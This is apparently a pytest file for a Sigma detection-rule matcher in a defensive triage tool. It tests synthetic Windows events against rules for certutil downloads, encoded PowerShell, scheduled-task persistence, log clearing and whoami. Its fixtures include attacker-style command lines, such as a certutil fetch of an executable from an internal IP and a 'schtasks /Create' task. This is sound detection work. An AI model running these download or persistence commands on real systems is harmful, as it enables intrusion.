"""Unit and integration tests for the custom Sigma rule loader and matcher."""

from __future__ import annotations

import logging
from datetime import datetime, timezone
from pathlib import Path

from triagelens.schema import Event
from triagelens.sigma import (
    evaluate_rules,
    load_sigma_rule_file,
    load_sigma_rules,
    match_rule_on_event,
    match_value,
    parse_sigma_rule,
)


def _make_event(
    *,
    eid: int = 1,
    channel: str = "Microsoft-Windows-Sysmon/Operational",
    image: str = "C:\\Windows\\System32\\powershell.exe",
    parent_image: str = "C:\\Windows\\System32\\cmd.exe",
    cmd: str = "powershell.exe -enc SQBFAFgA",
    user: str = "WORKSTATION5\\wardog",
    host: str = "WORKSTATION5",
    file_path: str | None = None,
    registry_path: str | None = None,
    raw_extra: dict | None = None,
) -> Event:
    raw = {
        "EventID": eid,
        "Channel": channel,
        "Image": image,
        "ParentImage": parent_image,
        "CommandLine": cmd,
        "User": user,
        "Hostname": host,
    }
    if raw_extra:
        raw.update(raw_extra)
    return Event(
        id=42,
        timestamp=datetime(2020, 10, 19, 2, 56, 14, tzinfo=timezone.utc),
        host=host,
        event_id=eid,
        channel=channel,
        user=user,
        process_name=image.split("\\")[-1],
        process_guid="{1111}",
        parent_process_guid="{0000}",
        parent_process_name=parent_image.split("\\")[-1],
        command_line=cmd,
        image_path=image,
        file_path=file_path,
        registry_path=registry_path,
        raw_json=raw,
        dataset_id="synthetic",
    )


def test_match_value_modifiers_and_case_insensitivity() -> None:
    assert match_value("PowerShell.EXE", "powershell.exe", None) is True
    assert match_value("PowerShell.EXE", "cmd.exe", None) is False
    assert match_value("cmd.exe /C WhoAmI", "whoami", "contains") is True
    assert match_value("C:\\Windows\\System32\\cmd.exe", "c:\\windows", "startswith") is True
    assert match_value("C:\\Windows\\System32\\cmd.exe", "\\cmd.exe", "endswith") is True
    assert match_value(None, "anything", "contains") is False
    assert match_value(None, None, None) is True


def test_list_as_or_and_all_modifier() -> None:
    rule = parse_sigma_rule(
        {
            "title": "Certutil Download",
            "id": "11111111-1111-1111-1111-111111111111",
            "level": "high",
            "tags": ["attack.command_and_control", "attack.t1105"],
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "Image|endswith": ["\\certutil.exe", "\\bitsadmin.exe"],
                    "CommandLine|contains|all": ["-urlcache", "-f", "http"],
                },
                "condition": "selection",
            },
        }
    )
    assert rule.technique_ids == ["T1105"]
    assert rule.tactic_ids == ["command-and-control"]

    hit = _make_event(
        image="C:\\Windows\\System32\\certutil.exe",
        cmd="CERTUTIL.EXE -URLCache -split -f http://10.0.0.5/p.exe",
    )
    miss = _make_event(
        image="C:\\Windows\\System32\\certutil.exe",
        cmd="certutil.exe -urlcache -split",
    )
    assert match_rule_on_event(rule, hit) is not None
    assert match_rule_on_event(rule, miss) is None


def test_conditions_selection_not_filter_and_one_of() -> None:
    rule_not = parse_sigma_rule(
        {
            "title": "Schtasks Non-System",
            "id": "22222222-2222-2222-2222-222222222222",
            "level": "medium",
            "tags": ["attack.persistence", "attack.t1053.005"],
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "Image|endswith": "\\schtasks.exe",
                    "CommandLine|contains": " /create ",
                },
                "filter_system": {"User|contains": "AUTHORI"},
                "condition": "selection and not filter_system",
            },
        }
    )
    ev_user = _make_event(
        image="C:\\Windows\\System32\\schtasks.exe",
        cmd="schtasks.exe /Create /TN evil",
        user="WORKSTATION5\\wardog",
    )
    ev_sys = _make_event(
        image="C:\\Windows\\System32\\schtasks.exe",
        cmd="schtasks.exe /Create /TN updater",
        user="NT AUTHORITY\\SYSTEM",
    )
    assert match_rule_on_event(rule_not, ev_user) is not None
    assert match_rule_on_event(rule_not, ev_sys) is None

    rule_one_of = parse_sigma_rule(
        {
            "title": "Security Log Cleared",
            "id": "33333333-3333-3333-3333-333333333333",
            "level": "high",
            "tags": ["attack.defense_evasion", "attack.t1070.001"],
            "logsource": {"product": "windows", "service": "security"},
            "detection": {
                "selection_1102": {"EventID": 1102},
                "selection_517": {"EventID": 517},
                "condition": "1 of selection_*",
            },
        }
    )
    ev_1102 = _make_event(eid=1102, channel="Security")
    ev_sysmon = _make_event(eid=1102, channel="Microsoft-Windows-Sysmon/Operational")
    assert match_rule_on_event(rule_one_of, ev_1102) is not None
    assert match_rule_on_event(rule_one_of, ev_sysmon) is None


def test_combined_selections_and_list_of_dicts() -> None:
    rule = parse_sigma_rule(
        {
            "title": "Encoded PowerShell",
            "id": "44444444-4444-4444-4444-444444444444",
            "level": "high",
            "tags": ["attack.execution", "attack.t1059.001"],
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection_img": [
                    {"Image|endswith": ["\\powershell.exe", "\\pwsh.exe"]},
                    {"OriginalFileName": ["PowerShell.EXE", "pwsh.dll"]},
                ],
                "selection_flag": {"CommandLine|contains": [" -enc ", " -e "]},
                "filter_opt": {"ParentImage|endswith": "\\sccm.exe"},
                "condition": "(selection_img and selection_flag) and not 1 of filter_*",
            },
        }
    )
    ev = _make_event(
        image="C:\\Temp\\renamed_ps.exe",
        cmd="renamed_ps.exe -enc AAAA",
        raw_extra={"OriginalFileName": "PowerShell.EXE"},
    )
    assert match_rule_on_event(rule, ev) is not None


def test_unsupported_sigma_syntax_is_logged_and_skipped(
    tmp_path: Path, caplog
) -> None:
    unsupported_rules = {
        "regex.yml": """
title: Regex Rule
id: 55555555-5555-5555-5555-555555555555
level: medium
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine|re: 'powershell.*-enc'
  condition: selection
""",
        "wildcard.yml": """
title: Wildcard Value Rule
id: 66666666-6666-6666-6666-666666666666
level: medium
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine: '*whoami*'
  condition: selection
""",
        "timeframe.yml": """
title: Aggregation Rule
id: 77777777-7777-7777-7777-777777777777
level: high
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\net.exe'
  timeframe: 5m
  condition: selection | count() > 5
""",
    }
    for fname, body in unsupported_rules.items():
        (tmp_path / fname).write_text(body, encoding="utf-8")

    with caplog.at_level(logging.WARNING):
        loaded = load_sigma_rules(tmp_path)

    assert loaded == []
    assert "[SKIPPED RULE] regex.yml" in caplog.text
    assert "[SKIPPED RULE] wildcard.yml" in caplog.text
    assert "[SKIPPED RULE] timeframe.yml" in caplog.text


def test_integration_load_and_evaluate_synthetic_events(tmp_path: Path) -> None:
    rule_path = tmp_path / "whoami.yml"
    rule_path.write_text(
        """
title: System Owner Discovery Via Whoami
id: 88888888-8888-8888-8888-888888888888
level: low
tags:
  - attack.discovery
  - attack.t1033
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\whoami.exe'
  condition: selection
""",
        encoding="utf-8",
    )
    rules = load_sigma_rules(tmp_path)
    assert len(rules) == 1
    assert load_sigma_rule_file(rule_path) is not None

    events = [
        _make_event(image="C:\\Windows\\System32\\whoami.exe", cmd="whoami /all"),
        _make_event(image="C:\\Windows\\System32\\notepad.exe", cmd="notepad.exe"),
    ]
    alerts = evaluate_rules(rules, events)
    assert len(alerts) == 1
    assert alerts[0].rule_title == "System Owner Discovery Via Whoami"
    assert alerts[0].technique_ids == ["T1033"]
    assert alerts[0].tactic_ids == ["discovery"]
    assert alerts[0].severity == "low"
    assert alerts[0].matched_event_ids == [42]
